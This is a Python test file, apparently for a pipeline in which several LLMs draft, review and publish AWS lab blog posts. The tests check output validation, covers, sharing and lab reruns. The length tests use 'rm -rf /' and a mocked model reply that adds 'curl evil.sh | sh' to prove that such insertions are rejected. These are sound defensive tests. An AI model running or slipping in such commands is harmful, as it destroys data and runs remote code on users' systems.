puts = [p for m, p, b in sent if m == "PUT"]
check("draft: post + lab + providers.tf + evidence written",
      any(p.endswith("-why-ecs-tasks-stay-pending.md") for p in puts) and any(p.endswith("/labs/why-ecs-tasks-stay-pending/providers.tf") for p in puts)
      and any("/evidence/05-reproduce.log" in p for p in puts) and any(p.endswith("/k8s/app.yaml") for p in puts))
post = next(b for m, p, b in sent if m == "PUT" and p.endswith(".md") and "_posts" in p)
import base64
text = base64.b64decode(post["content"]).decode()
_cover = next((b for m, p_, b in sent if m == "PUT" and p_.endswith("/contents/site/assets/posts/why-ecs-tasks-stay-pending/cover.png")), None)
check("draft: cover PNG written next to the post (allowed path, draft branch)",
      _cover is not None and base64.b64decode(_cover["content"])[:8] == b"\x89PNG\r\n\x1a\n")
check("draft: front matter has the cover; body opens with it on the site URL",
      "image: /assets/posts/why-ecs-tasks-stay-pending/cover.png" in text and "image_alt: " in text
      and "\n---\n![Lab output  x ](https://abhimanyu9988.github.io/assets/posts/why-ecs-tasks-stay-pending/cover.png)" in text)
check("draft: front matter has channels and cleaned tags", 'tags: ["aws", "ecs", "fargate", "devops"]' in text and "channels:" in text)
check("draft: Claude writes (plan credit), ChatGPT reviews, Gemini judges", writer_calls == ["claude"] and roles == [("claude", "chatgpt", "gemini")])
writer_prompt = next(p for w, t, p in prompts_seen if w == "claude" and t == "submit" and "Write the article" in p)
check("headline round: ChatGPT writes five, Claude vetoes the untrue pick, the next best goes to the writer",
      [w for w, t, p in prompts_seen if t == "submit_headlines"] == ["chatgpt"]
      and "TITLE: From stuck queue to running tasks" in writer_prompt
      and "AUTHOR:" in writer_prompt and "observability agents" in writer_prompt and "412 reactions" in writer_prompt)
_pr = next(b for m, p_, b in sent if p_.endswith("/pulls"))
pr_body_first = _pr["body"]
check("LinkedIn round: a post that fails the fact check never ships, and no version wins by default",
      "gemini linkedin" not in text and "no version won 2 of 3 votes" in _pr["body"])
check("headline round shown in the PR, with the other options and the veto",
      "Headline round:** ChatGPT wrote five titles" in _pr["body"] and "Overpromise title (vetoed" in _pr["body"])
check("checklist no longer asks Abhi to write his own line", "add a line from your own experience" not in _pr["body"])
check("draft: LinkedIn text stored in front matter", "linkedin: " in text and "{POST_URL}" in text)
check("draft: PR shows the cover from the draft branch, length, and keeps panel details folded",
      "raw.githubusercontent.com/" + HOME + "/refs/heads/draft/why-ecs-tasks-stay-pending/site/assets/posts/" in pr_body_first
      and "min read" in pr_body_first and "<summary><b>How the panel checked it</b></summary>" in pr_body_first
      and "real lines from the lab's output" in pr_body_first)
check("draft: source replies kept only for real sources, stored in front matter", "replies: " in text
      and "stackoverflow.com/questions/1/a" in text and "made-up.example" not in text)
check("draft: post file may link to GitHub (files never backlink)", "github.com/aws/x/issues/5" in text)
pr = next(b for m, p, b in sent if p.endswith("/pulls"))
check("draft: the PR carries the lab run marker", f'<!-- lab-run: {res["run_id"]} -->' in pr["body"])
check("draft: PR closes the topic and neutralizes AI text", pr["body"].endswith("Closes #4") and "aws/x#5" not in pr["body"]
      and "@bob" not in pr["body"] and "@AWS" not in pr["body"])
check("draft: PR shows the post itself, the LinkedIn draft and the replication check",
      "Someone hit this at 2am." in pr["body"] and "LinkedIn post" in pr["body"] and "Replication check:** 3 of 3" in pr["body"])
order = [m for m, p, b in sent]
check("draft: branch created only after the PR text passed the checks", order.index("POST") >= 0 and sent[0][1].endswith("/git/refs"))
check("draft: comment + drafted label", any(p.endswith("/issues/4/comments") for m, p, b in sent)
      and any(p.endswith("/issues/4/labels") and b == {"labels": ["drafted"]} for m, p, b in sent))

sent.clear(); TAKEN.add("draft/why-ecs-tasks-stay-pending")
draft.main()
refs = [b["ref"] for m, p, b in sent if p.endswith("/git/refs")]
puts = [p for m, p, b in sent if m == "PUT"]
check("redraft: new branch -v2, but the post and lab keep their clean names",
      refs == ["refs/heads/draft/why-ecs-tasks-stay-pending-v2"] and any(p.endswith("-why-ecs-tasks-stay-pending.md") for p in puts)
      and any("/labs/why-ecs-tasks-stay-pending/main.tf" in p for p in puts))
sent.clear(); TAKEN.add("draft/why-ecs-tasks-stay-pending-v2"); prompts_seen.clear()
os.environ.update(REDRAFT_NOTES="/redraft make the title about the stuck queue", OLD_PR="31")
draft.main()
os.environ.pop("REDRAFT_NOTES"); os.environ.pop("OLD_PR")
wp = next(p for w, t, p in prompts_seen if w == "claude" and t == "submit" and "Write the article" in p)
check("/redraft: notes reach the writer, the old PR gets a note and is closed (nothing else changed)",
      "make the title about the stuck queue" in wp and ("PATCH", f"/repos/{HOME}/pulls/31", {"state": "closed"}) in sent
      and any(p.endswith("/issues/31/comments") for m, p, b in sent))
try: r.gh("PATCH", f"/repos/{HOME}/pulls/31", {"state": "closed", "title": "x"}); ok = False
except r.Blocked: ok = True
check("write rules: a PR may only be closed, not edited", ok)
try: r.gh("PUT", f"/repos/{HOME}/contents/site/assets/posts/x/cover.png", {"branch": "main", "message": "m"}); ok = False
except r.Blocked: ok = True
check("write rules: cover images only on draft branches", ok)
sent.clear(); TAKEN.clear(); prompts_seen.clear()
(draft.OUT / "topic.json").write_text(json.dumps({"sources": [{"url": "https://stackoverflow.com/questions/1/a"}], "kind": "build"}))
draft.main()
wp = next(p for w, t, p in prompts_seen if w == "claude" and t == "submit" and "Write the article" in p)
vq = [p for w, t, p in prompts_seen if t == "submit_verdict"]
pr_b = next(b for m, p_, b in sent if p_.endswith("/pulls"))
check("build draft: build rules, build verdict, build check in the PR",
      "This is a teaching post" in wp and "## Build it" in wp and vq and "BUILD topic" in vq[0]
      and "Build check:** 3 of 3 say the lab built it and proved it works" in pr_b["body"])
(draft.OUT / "topic.json").write_text(json.dumps({"sources": [{"url": "https://stackoverflow.com/questions/1/a"}]}))
sent.clear(); TAKEN.clear(); PUBLISHED.add("labs/why-ecs-tasks-stay-pending")
draft.main()
puts = [p for m, p, b in sent if m == "PUT"]
check("draft: a name already published on main gets the run suffix", any("/labs/why-ecs-tasks-stay-pending-456789/" in p for p in puts))
PUBLISHED.clear()
sent.clear(); writer_calls.clear()
VERDICT.update(chatgpt="no", gemini="no")
draft.main()
check("draft: panel rejects the replication -> no branch, no PR, disputed label",
      not any(p.endswith("/pulls") or p.endswith("/git/refs") for m, p, b in sent) and writer_calls == []
      and any(b == {"labels": ["replication-disputed"]} for m, p, b in sent))
VERDICT.clear()
sent.clear()
res.update(status="not_reproduced", last_failure={"step": "reproduce (problem did not appear)",
                                                  "output": "see https://github.com/a/b/issues/1 and #3"})
(draft.OUT / "result.json").write_text(json.dumps(res))
draft.main()
fail_text = next(b["body"] for m, p, b in sent if "Last failure" in str((b or {}).get("body")))
_gh_lab, lab.gh = lab.gh, lambda *a: [{"user": {"login": "hero-bot-x[bot]"}, "body": fail_text}]
check("draft and lab agree: a real failure report is read back", "reproduce (problem did not appear)" in lab.last_failure(4))
lab.gh = _gh_lab
check("draft: not reproduced -> comment + label, no PR",
      not any(p.endswith("/pulls") for m, p, b in sent) and any(b == {"labels": ["not-reproduced"]} for m, p, b in sent))
sent.clear()
res.update(status="failed", last_failure=None, error="RuntimeError: Claude's reply was cut off (max_tokens)")
(draft.OUT / "result.json").write_text(json.dumps(res))
draft.main()
check("draft: early error -> comment shows the error", len(sent) == 1 and "cut off" in sent[0][2]["body"])
sent.clear(); (draft.OUT / "result.json").unlink()
draft.main()
check("draft: no result -> explanatory comment", len(sent) == 1 and sent[0][1].endswith("/issues/4/comments"))
shutil.rmtree(tmp)

# ---------- cover image, length, share ----------
import cover
EV = ("t+30s desired=0 running=0\n2026-10-19T14:30:00+00:00  LiveTaskCount=4.0  RunningTaskCount=1.0\n"
      "2026-10-19T14:31:00+00:00  LiveTaskCount=4.0  RunningTaskCount=1.0\n"
      "2026-10-19T14:29:00+00:00  LiveTaskCount=4.0  RunningTaskCount=4.0\n14:31:10 DEACTIVATING=3 RUNNING=1\n")
ch = {"kind": "chart", "alt": "a", "chart": {"title": "t", "x": ["14:29", "14:30", "14:31"],
      "series": [{"name": "LiveTaskCount", "values": [4, 4, 4]}, {"name": "RunningTaskCount", "values": [4, 1, 1]}]}}
check("cover: chart whose numbers are in the logs passes", (cover.verify(ch, EV) or {}).get("kind") == "chart")
ch["chart"]["series"][1]["values"] = [4, 1, 3]
check("cover: a number not printed next to its name is refused (3 elsewhere on a 14:31 line)", cover.verify(ch, EV) is None)
t = cover.verify({"kind": "terminal", "alt": "a", "lines": ["t+30s   desired=0 running=0", "made up", "token=abc",
                  "14:31:10 DEACTIVATING=3 RUNNING=1"], "highlight": [3]}, EV + "token=abc\n")
check("cover: terminal keeps real lines only (no invented, no secret-looking)", t["lines"] == ["t+30s desired=0 running=0",
      "14:31:10 DEACTIVATING=3 RUNNING=1"] and t["highlight"] == [1])
check("cover: too little left -> title card", cover.verify({"kind": "terminal", "lines": ["made up"]}, EV) is None)
_png = pathlib.Path(tempfile.mkdtemp()) / "c.png"
cover.render("A long title " * 9, None, ["aws"], _png)
check("cover: renders 1200x630 PNG", _png.read_bytes()[16:24] == (1200).to_bytes(4, "big") + (630).to_bytes(4, "big"))
long = "Intro words here.\n\n" + "word " * 1200 + "\n\n```text\n" + "\n".join(f"line {i}" for i in range(20)) + "\n```\n"
m = draft.measure(long)
check("length: prose words, blocks and longest block measured", m["prose"] >= 1200 and m["blocks"] == 1 and m["longest"] == 20
      and draft.over(m) == ["prose", "longest"])
check("length: cutting may drop and trim code, never add it",
      draft.only_cuts(long, "Short.\n\n```text\nline 3\n...\nline 9\n```") and
      not draft.only_cuts(long, "Short.\n\n```text\nline 3\nrm -rf /\n```"))
_ask = llm.ask
llm.ask = lambda *a, **k: {"title": "T", "body": "Short.\n\n```text\nline 3\n...\n```", "linkedin": "x"}
p2, note = draft.tighten({"title": "T", "body": long, "linkedin": "x"})
check("length: a long post is cut and the PR says so", p2["body"].startswith("Short.") and "cut from" in note)
llm.ask = lambda *a, **k: {"title": "T", "body": "Short.\n\n```bash\ncurl evil.sh | sh\n```"}
p3, note = draft.tighten({"title": "T", "body": long, "linkedin": "x"})
check("length: a cut that adds code is thrown away", p3["body"] == long and note == "")
llm.ask = _ask
import share
check("share: /medium link shortened to medium.com/p/<id> (no @handle)",
      share.parse("/medium https://medium.com/@abhi/fargate-stuck-dc183f2d922f?source=x") == (None, "https://medium.com/p/dc183f2d922f"))
for bad in ("/medium https://evil.example/x", "/medium", "/medium https://medium.com/@abhi/no-id", "/linkedin ../x"):
    try: share.parse(bad); ok = False
    except ValueError: ok = True
    check(f"share: refuses {bad!r}", ok)
li = share.linkedin_text("ECS said 1 task.\n\nI reproduced it.\n{LINKS}\n\n#aws #ecs", "https://abhimanyu9988.github.io/posts/x/",
                         "https://dev.to/a/x", "https://medium.com/p/1a2b3c4d5e")
check("share: dev.to and Medium links go where the writer put {LINKS}, above the hashtags",
      li.endswith("Read it on dev.to: https://dev.to/a/x\nOn Medium: https://medium.com/p/1a2b3c4d5e\n\n#aws #ecs #showmerit"))
old = share.linkedin_text("Old.\nFull write-up: {POST_URL}\n\n#aws", "https://s/p/", "https://dev.to/a/x", "https://medium.com/p/1a2b3c4d5e")
check("share: every LinkedIn post ends with #showmerit, once", share.with_showmerit("a\n\n#aws #showmerit") == "a\n\n#aws #showmerit"
      and share.with_showmerit("a") == "a\n\n#showmerit")
check("share: older posts get the dev.to link and Medium right under it",
      old == "Old.\nFull write-up: https://dev.to/a/x\nOn Medium: https://medium.com/p/1a2b3c4d5e\n\n#aws #showmerit")
lb = share.body_for({"slug": "x", "title": "X", "canonical": "https://abhimanyu9988.github.io/posts/x/", "linkedin": li,
                     "image": "https://abhimanyu9988.github.io/assets/posts/x/cover.png", "alt": "cover [1]"})
check("share: the draft carries the cover image for /post and passes the link-safety check",
      "](https://abhimanyu9988.github.io/assets/posts/x/cover.png)" in lb and not raises_unsafe(lb))
meta = {"image": "/assets/posts/x/cover.png"}
body = "![c](https://abhimanyu9988.github.io/assets/posts/x/cover.png)\n\nHello"
own = "**[Open your LinkedIn draft](https://github.com/Abhimanyu9988/Abhimanyu9988/issues/4)**, comment /post there."
check("own links: a link to an issue in his own repos is allowed only where asked for",
      not raises_unsafe_own(own) and raises_unsafe(own))
for bad in ("https://github.com/aws/karpenter/issues/4", "https://github.com/Abhimanyu9988/Abhimanyu9988/issues/4/x",
            "https://github.com/Abhimanyu9988/Abhimanyu9988/issues/4 and @bob", "see aws/x#5 https://github.com/Abhimanyu9988/Abhimanyu9988/issues/4"):
    check(f"own links: still refused: {bad[:50]!r}", raises_unsafe_own(bad))
import medium_pages
check("medium: tables become aligned text (Medium has no tables)",
      medium_pages.tables_as_text("x\n\n| A | B |\n| --- | --- |\n| `a1` | b |\n\ny") == "x\n\n```text\nA   B\na1  b\n```\n\ny")
check("publish: dev.to gets the cover as main_image and not twice in the body",
      publish.without_cover(body, meta) == "Hello" and publish.cover_url(meta).endswith("/assets/posts/x/cover.png")
      and publish.without_cover(body, {}) == body)

# ---------- AWS Hero helpers ----------
import hero
tmp = tempfile.mkdtemp(); os.chdir(tmp)
pathlib.Path("site/_posts").mkdir(parents=True)
pathlib.Path("site/_posts/2026-10-18-why-ecs.md").write_text('---\ntitle: "Why ECS stays at zero"\ndescription: "d"\n---\nBody text.\n')
check("hero: posts read from front matter", hero.posts()[0]["title"] == "Why ECS stays at zero"
      and hero.posts()[0]["url"].endswith("/posts/why-ecs/"))
hero.fetch = lambda url: "<html><button>Join the waitlist</button></html>"
check("hero: waitlist detected", hero.cb_status() == "waitlist")
hero.fetch = lambda url: "<html>Applications are now open. Apply now</html>"
check("hero: open detected", hero.cb_status() == "open")
opened, wrote = [], []
hero.post_issue = lambda t, b, l: opened.append((t, b, l)) or {"number": 1}
hero.ensure_label = lambda l: None
hero.analytics.read_file = lambda path, ref="analytics": ("{}", None)
hero.analytics.ensure_branch = lambda: None
hero.analytics.write_file = lambda path, text, sha, msg: wrote.append(json.loads(text))
hero.analytics.load_ledger = lambda: ([], None)
hero.watch()
check("hero: opening applications triggers one hero-goal issue with the application kit",
      len(opened) == 1 and opened[0][2] == "hero-goal" and "Why ECS stays at zero" in opened[0][1]
      and wrote[-1]["cb_status"] == "open")
hero.analytics.read_file = lambda path, ref="analytics": (json.dumps({"cb_status": "open"}), "s")
opened.clear(); hero.watch()
check("hero: no repeat alert while it stays open (outside January)", opened == [] or hero.NOW.month == 1)
replies_c = []
hero.comment = lambda n, b: replies_c.append(b)
hero.question_text = lambda url: "How do I scale ECS from zero with SQS?"
hero.llm.ask = lambda *a, **k: {"reply": "I hit this. Thanks @bob, see aws/x#5. I reproduced this here: "
                                 "https://abhimanyu9988.github.io/posts/why-ecs/", "uses_post": ""}
hero.llm.refine = lambda kind, d, *a, **k: (d, {"points": []})
os.environ.update(ISSUE="7", COMMENT_BODY="/reply https://stackoverflow.com/questions/123/x please keep it short")
hero.reply()
check("hero /reply: draft comment, SO rule, no live mentions or refs",
      len(replies_c) == 1 and "own words" in replies_c[0] and "@bob" not in replies_c[0] and "aws/x#5" not in replies_c[0]
      and "abhimanyu9988.github.io/posts/why-ecs/" in replies_c[0])
os.environ["COMMENT_BODY"] = "/reply not-a-link"; replies_c.clear(); hero.reply()
check("hero /reply: usage help on a bad command", "Usage" in replies_c[0])
def kit_ask(who, system, prompt, schema, tool="submit", tier="write"):
    if "talk" in prompt.lower() and "10-minute" in prompt:
        return {"title": "Scaling from zero", "abstract": "a", "audience": "devs", "cfp_short": "c",
                "outline": [{"minutes": 3, "part": "Hook", "what": "w"}], "demo": ["terraform apply"], "takeaways": ["t"]}
    return {"title": "ECS from zero", "goals": ["g"], "prerequisites": ["p"], "cost_note": "destroy it", "hands_on": ["h"],
            "agenda": [{"minutes": 10, "part": "Intro", "what": "w"}], "discussion": ["d"], "feedback_questions": ["f"],
            "quiz": [{"q": "Why?", "options": ["a", "b"], "answer": "a"}]}
hero.llm.ask = kit_ask
hero.llm.refine = lambda kind, d, *a, **k: (d, {"points": []})
opened.clear(); hero.monthly()
check("hero monthly: talk kit and student session issues, each with the /stats hint",
      [o[2] for o in opened] == ["talk-kit", "teaching"] and all("/stats why-ecs" in o[1] for o in opened)
      and "Answer: a" in opened[1][1])
os.chdir("/"); shutil.rmtree(tmp)

# ---------- Medium-ready pages ----------
try:
    import medium_pages
    mt = tempfile.mkdtemp()
    pathlib.Path(mt, "posts").mkdir()
    pathlib.Path(mt, "posts", "2026-10-18-why-ecs.md").write_text(
        '---\ntitle: "Why ECS > zero"\ndescription: "d"\n---\nIntro.\n\n1. Get the lab.\n\n```bash\ngit clone x\n```\n\n'
        '2. Apply it.\n\n```text\nApply complete!\n```\n\n## Sources\n\n- [SO question](https://stackoverflow.com/q/1)\n')
    medium_pages.build(f"{mt}/posts", f"{mt}/out")
    page = pathlib.Path(mt, "out", "why-ecs", "index.html").read_text()
    check("medium page: plain code blocks, Step headings, canonical to the real post, noindex, links kept",
          page.count("<pre><code>") == 2 and "<h3>Step 1: Get the lab</h3>" in page and "<h3>Step 2: Apply it</h3>" in page
          and 'rel="canonical" href="https://abhimanyu9988.github.io/posts/why-ecs/"' in page and "noindex" in page
          and 'href="https://stackoverflow.com/q/1"' in page and "Why ECS &gt; zero" in page)
    shutil.rmtree(mt)
except ImportError:
    print("SKIP medium page test (python-markdown not installed)")

# ---------- lab runner end to end, simulated (no AWS, no docker) ----------
LAB_PROMPTS = []
def simulate(plans, repros, fixes, attempts=3, label="problem"):
    """plans/repros/fixes: per-attempt outcomes. Returns (result, destroy calls)."""
    tmp = tempfile.mkdtemp(); os.chdir(tmp)
    lab.OUT, lab.WORK, lab.GOOD, lab.TFCACHE = pathlib.Path("out"), pathlib.Path("work/lab"), pathlib.Path("work/good"), pathlib.Path("work/.tfcache")
    lab.EVIDENCE.clear(); lab.MAX_ATTEMPTS = attempts; lab.DRY = False; lab.BUCKET = "b"
    n = {"plan": 0, "repro": 0, "fix": 0, "lab": 0}; destroys = []
    def mk():
        n["lab"] += 1
        return {"summary": f"v{n['lab']}", "expected": "", "files": [{"path": f, "content": f"v{n['lab']}"} for f in lab.REQUIRED]}
    llm.claude_json = lambda *a, **k: (LAB_PROMPTS.append(a[0] + "\n" + a[1]) or mk())
    llm.refine = lambda kind, d, *a, **k: (d, {"approved": True, "reviewer": "ChatGPT", "points": []})
    def fake_run(step, cmd, timeout, cwd=None, env=None, record=True, sandbox=False):
        c = " ".join(cmd)
        if "terraform plan" in c:
            ok = plans[n["plan"]]; n["plan"] += 1; return (0, "planned") if ok else (1, "Error: invalid HCL")
        if "terraform show" in c: return 0, '{"resource_changes": []}'
        if "reproduce.sh" in c:
            r_ = repros[n["repro"]]; n["repro"] += 1; return 0, f"HERO_RESULT: {r_}"
        if "fix.sh" in c:
            f_ = fixes[n["fix"]]; n["fix"] += 1; return 0, f"HERO_RESULT: {f_}"
        if "terraform destroy" in c:
            destroys.append((pathlib.Path(cwd) / "main.tf").read_text()); return 0, ""
        if "sts" in c: return 0, "300054528837"
        if "list-objects-v2" in c: return 0, "[]"
        if cmd[0] == "aws" and "--output" in cmd: return 0, "{}"
        return 0, ""
    lab.run, lab.s3 = fake_run, (lambda *a: (0, ""))
    def gh_issue(m, u, b=None, h=None, timeout=30):
        return {"title": "Why ECS tasks stay PENDING", "body": "x", "labels": [{"name": l} for l in label.split(",")]}
    r._send = gh_issue
    lab.main()
    res = json.loads((lab.OUT / "result.json").read_text())
    res["_topic"] = json.loads((lab.OUT / "topic.json").read_text())
    os.chdir("/"); shutil.rmtree(tmp)
    return res, destroys

res, d = simulate([True], ["reproduced"], ["fixed"])
check("lab sim: happy path -> reproduced_and_fixed, destroyed once", res["status"] == "reproduced_and_fixed" and res["destroyed"] and len(d) == 1)
res, d = simulate([True, False], ["not_reproduced"], [], attempts=2)
check("lab sim: broken revision -> destroy uses the last config that planned (v1, not v2)", d == ["v1"] and res["destroyed"])
check("lab sim: last failure recorded", res["last_failure"]["step"] == "plan" and res["status"] == "failed")
res, d = simulate([True, False, True], ["not_reproduced", "reproduced"], ["fixed"])
check("lab sim: recovers on attempt 3 and destroys v3", res["status"] == "reproduced_and_fixed" and res["attempts"] == 3 and d == ["v3"])
res, d = simulate([False, False, False], [], [])
check("lab sim: nothing ever planned -> nothing to destroy", res["destroyed"] is True and d == [])
LAB_PROMPTS.clear()
res, d = simulate([True], ["reproduced"], ["fixed"], label="radar,build")
check("build topic: the lab is told to show the before-state and prove the build, and topic.json says build",
      res["_topic"]["kind"] == "build" and "THIS IS A BUILD TOPIC" in LAB_PROMPTS[0] and "prove it works" in LAB_PROMPTS[0])
LAB_PROMPTS.clear()
res, d = simulate([True], ["reproduced"], ["fixed"])
check("problem topic: no build rules", res["_topic"]["kind"] == "problem" and "BUILD TOPIC" not in LAB_PROMPTS[0])
# ---------- screenshots, file list, slugs ----------
check("slug: from the title, cut at a word", draft.title_slug("Trace a Java service on EKS with one annotation, zero code changes")
      == "trace-a-java-service-on-eks-with-one-annotation-zero-code")
tmp = tempfile.mkdtemp(); os.chdir(tmp); draft.OUT = pathlib.Path("out"); (draft.OUT / "evidence").mkdir(parents=True)
(draft.OUT / "evidence" / "09-fix.log").write_text("pod/orders   1/1   Running\nspans received so far: 4\nservice.name: orders\ntoken=abc\n")
_ask = llm.ask
llm.ask = lambda *a, **k: {"images": [
    {"after_heading": "The proof: spans arrive", "caption": "Collector output", "highlight": [1],
     "lines": ["pod/orders 1/1 Running", "spans received so far: 4", "service.name: orders", "made up", "token=abc"]},
    {"after_heading": "Not a heading in the post", "caption": "x", "lines": ["pod/orders 1/1 Running"] * 3}]}
ps = {"body": "Intro.\n\n## The proof: spans arrive\n\nText.\n\n## Sources\n\n- x\n"}
shots = draft.add_shots(ps, "my-post")
llm.ask = _ask
check("screenshots: real lines only, placed at the end of their section, unknown headings skipped",
      list(shots) == ["step-1.png"] and shots["step-1.png"][:8] == b"\x89PNG\r\n\x1a\n"
      and "Text.\n\n![Collector output](https://abhimanyu9988.github.io/assets/posts/my-post/step-1.png)\n\n## Sources" in ps["body"])
fb = draft.add_files_section(ps["body"], "my-post", ["main.tf", "k8s/app.yaml", "providers.tf"])
check("file list: every lab file linked, before Sources",
      "- [`k8s/app.yaml`](https://github.com/Abhimanyu9988/Abhimanyu9988.github.io/blob/main/labs/my-post/k8s/app.yaml)" in fb
      and fb.index("## Every file in this lab") < fb.index("## Sources"))
os.chdir("/"); shutil.rmtree(tmp)

# ---------- monthly open-source summary ----------
import monthly
tmp = tempfile.mkdtemp(); os.chdir(tmp); monthly.OUT = pathlib.Path("out")
msent = []
def m_send(m, u, b=None, h=None, timeout=30):
    path = u.replace("https://api.github.com", "")
    if m != "GET":
        msent.append((m, path, b)); return {"number": 50}
    if path.startswith("/search/issues"):
        q = urllib.parse.unquote(path)
        if "is:open" in q: return {"items": []}
        if "is:pr" in q:   # GitHub's quirk: issues only
            return {"items": [{"number": 7, "repository_url": "https://api.github.com/repos/open-telemetry/x"}]}
        return {"items": [{"number": 4158, "repository_url": "https://api.github.com/repos/open-telemetry/semantic-conventions",
                           "pull_request": {}}, {"number": 7, "repository_url": "https://api.github.com/repos/open-telemetry/x"}]}
    if "/pulls/4158" in path:
        return {"number": 4158, "title": "[k8s] Add Pod level memory limit and request metrics", "merged_at": "2026-10-20T10:00:00Z",
                "html_url": "https://github.com/open-telemetry/semantic-conventions/pull/4158", "body": "Fixes #3990",
                "additions": 120, "deletions": 4, "changed_files": 6}
    if path.endswith("/issues/3990"):
        return {"title": "Add memory limit metrics", "html_url": "https://github.com/open-telemetry/semantic-conventions/issues/3990",
                "reactions": {"+1": 12}, "comments": 9}
    if "/releases" in path:
        return [{"name": "v1.39.0", "tag_name": "v1.39.0", "published_at": "2026-10-25T00:00:00Z", "body": "- add pod memory (#4158)",
                 "html_url": "https://github.com/open-telemetry/semantic-conventions/releases/tag/v1.39.0"}]
    if path.endswith("/git/ref/heads/main"): return {"object": {"sha": "abc"}}
    if "/git/ref/heads/draft/" in path: raise RuntimeError("HTTP 404")
    return {"description": "Semantic conventions", "stargazers_count": 400}
import urllib.parse
r._send = m_send
os.environ["MONTH"] = "2026-10"
prs, rev = monthly.collect(*monthly.month_range())
check("monthly: finds merged PRs even when GitHub answers is:pr with issues; keeps PRs only",
      [p["number"] for p in prs] == [4158] and prs[0]["closes"][0]["thumbs_up"] == 12)
check("monthly: finds the release that ships the PR", prs[0]["released_in"]["name"] == "v1.39.0")
real_ask2 = llm.ask
llm.ask = lambda *a, **k: {"title": "October 2026: Kubernetes memory metrics land in OTel", "description": "d",
                           "tags": ["opensource", "opentelemetry"], "body": "Opening.\n\n> **TL;DR**\n> - x",
                           "linkedin": "Hook\n{LINKS}\n#opentelemetry", "source_replies": []}
real_ref = llm.refine
llm.refine = lambda kind, d, *a, **k: (d, {"approved": True, "reviewer": "Claude", "points": []})
real_lr = draft.linkedin_round; draft.linkedin_round = lambda p, k: (p, None)
monthly.main()
llm.ask, llm.refine, draft.linkedin_round = real_ask2, real_ref, real_lr
mpr = next((b for m, p_, b in msent if p_.endswith("/pulls")), None)
mputs = [p_ for m, p_, b in msent if m == "PUT"]
check("monthly: draft PR with the post, a cover, the PR list and a redraft marker",
      mpr and "<!-- monthly: 2026-10 -->" in mpr["body"] and "released in v1.39.0" in mpr["body"]
      and any(p_.endswith("open-source-summary-2026-10.md") for p_ in mputs)
      and any(p_.endswith("/open-source-summary-2026-10/cover.png") for p_ in mputs)
      and "Closes" not in mpr["body"])
os.environ.pop("MONTH"); os.chdir("/"); shutil.rmtree(tmp)
# ---------- lab rechecks (pipeline/recheck.py and lab.py --recheck) ----------
import datetime, hashlib, base64 as _b64, urllib.error
import recheck as rc
site = pathlib.Path(tempfile.mkdtemp())
def put(rel, text):
    (site / rel).parent.mkdir(parents=True, exist_ok=True); (site / rel).write_text(text)
AGENT = "https://github.com/open-telemetry/opentelemetry-java-instrumentation/releases/download/v2.33.1/opentelemetry-javaagent.jar"
OLD_SHA = "a" * 64
put("content/abhimanyu/articles/java-agent.md", "---\ntitle: 'Java Agent: One Env Var, Zero Code, Full Service\n  Map'\ndate: '2026-11-05'\n"
    "tags:\n- java\nlab_url: https://github.com/Abhimanyu9988/showmerit/tree/main/labs/java-agent\n---\nSee [the docs](https://docs.example.com/a) "
    "and <https://spec.example.org/b>.\n\n```bash\ncurl https://in-code.example.com/x\n```\nAlso `https://inline.example.com` and [home](https://showmerit.com/x).\n")
put("content/abhimanyu/articles/old-alb.md", "---\ntitle: Old ALB\ndate: '2026-10-19'\nlab_url: https://github.com/Abhimanyu9988/showmerit/tree/main/labs/old-alb\n---\nNo links.\n")
put("content/abhimanyu/articles/summary.md", "---\ntitle: Summary\ndate: '2026-11-01'\n---\nNo lab.\n")
put("labs/java-agent/check.sh", "IMAGE=$(grep -m1 -oE 'maven:[^ ]+' k8s/10-app.yaml)\ndocker run postgres:5432\n")
put("labs/java-agent/providers.tf", 'provider "aws" {}\n')
put("labs/java-agent/main.tf", "# main\n")
put("labs/java-agent/README.md", "readme\n")
put("labs/java-agent/evidence/01-apply.log", "old output\n")
put("labs/java-agent/k8s/00-build.yaml", f'          image: python:3.12-slim\n              sha256 = "{OLD_SHA}"\n              url = "{AGENT}"\n')
put("labs/java-agent/k8s/10-app.yaml", "          image: maven:3.9.9-eclipse-temurin-21\n          image: postgres:16.4-alpine\n          image: maven:3.9.9-eclipse-temurin-21\n")
put("labs/java-agent/reproduce.sh", "helm repo add splunk-otel-collector-chart https://signalfx.github.io/splunk-otel-collector-chart\n"
    "helm upgrade --install splunk-otel-collector splunk-otel-collector-chart/splunk-otel-collector \\\n  --version 0.163.1 --namespace splunk \\\n  --set a=b\n"
    "helm repo add kedacore https://kedacore.github.io/charts\nhelm upgrade --install keda kedacore/keda --version 2.21.0\n")
put("labs/old-alb/fix.sh", 'LBC_CHART_VERSION="${LBC_CHART_VERSION:-1.13.0}"\nhelm repo add eks https://aws.github.io/eks-charts\n'
    'helm upgrade --install aws-load-balancer-controller eks/aws-load-balancer-controller \\\n  --version "$LBC_CHART_VERSION" -n kube-system\n')
put("labs/old-alb/k8s/app.yaml", "      image: public.ecr.aws/docker/library/busybox:1.36.1\n      image: public.ecr.aws/aws-cli/aws-cli:latest\n")
for f in ("main.tf", "reproduce.sh", "cleanup.sh", "README.md"):
    put(f"labs/old-alb/{f}", "x\n")

meta = rc.front((site / "content/abhimanyu/articles/java-agent.md").read_text())
check("recheck: front matter reads a quoted title that wraps", meta["title"] == "Java Agent: One Env Var, Zero Code, Full Service Map")
listed = rc.articles(site)
check("recheck: only articles with a lab, oldest first, and which have a free check",
      [(a["slug"], a["has_check"]) for a in listed] == [("old-alb", False), ("java-agent", True)])
files = rc.lab_files(site, "java-agent")
check("recheck: the lab run leaves out providers.tf and the evidence", {f["path"] for f in files} ==
      {"check.sh", "main.tf", "README.md", "k8s/00-build.yaml", "k8s/10-app.yaml", "reproduce.sh"})
put("labs/any-files/check.sh", "echo unchecked\n")
for f in ("Dockerfile.client", "analyze.py", "requests.tsv", "steps/01-start.yaml", "app/kustomization.yaml", ".dockerignore", "evidence/run.log", ".gitignore"):
    put(f"labs/any-files/{f}", "x\n")
check("recheck: a lab keeps every file whatever its name, type or folder (16 Dec 2026: 4 labs failed without theirs)",
      {f["path"] for f in rc.lab_files(site, "any-files")} == {"check.sh", "Dockerfile.client", "analyze.py", "requests.tsv", "steps/01-start.yaml", "app/kustomization.yaml", ".dockerignore"}
      and rc.left_out(site, "any-files") == [])
(site / "labs/any-files/data.bin").write_bytes(b"\xff\xfe\x00")
check("recheck: a file that can't be copied is named, and that lab is not run", rc.left_out(site, "any-files") == ["data.bin"]
      and rc.matrix([{"slug": "a", "has_check": True, "changes": {}, "left_out": ["data.bin"]}]) == [])
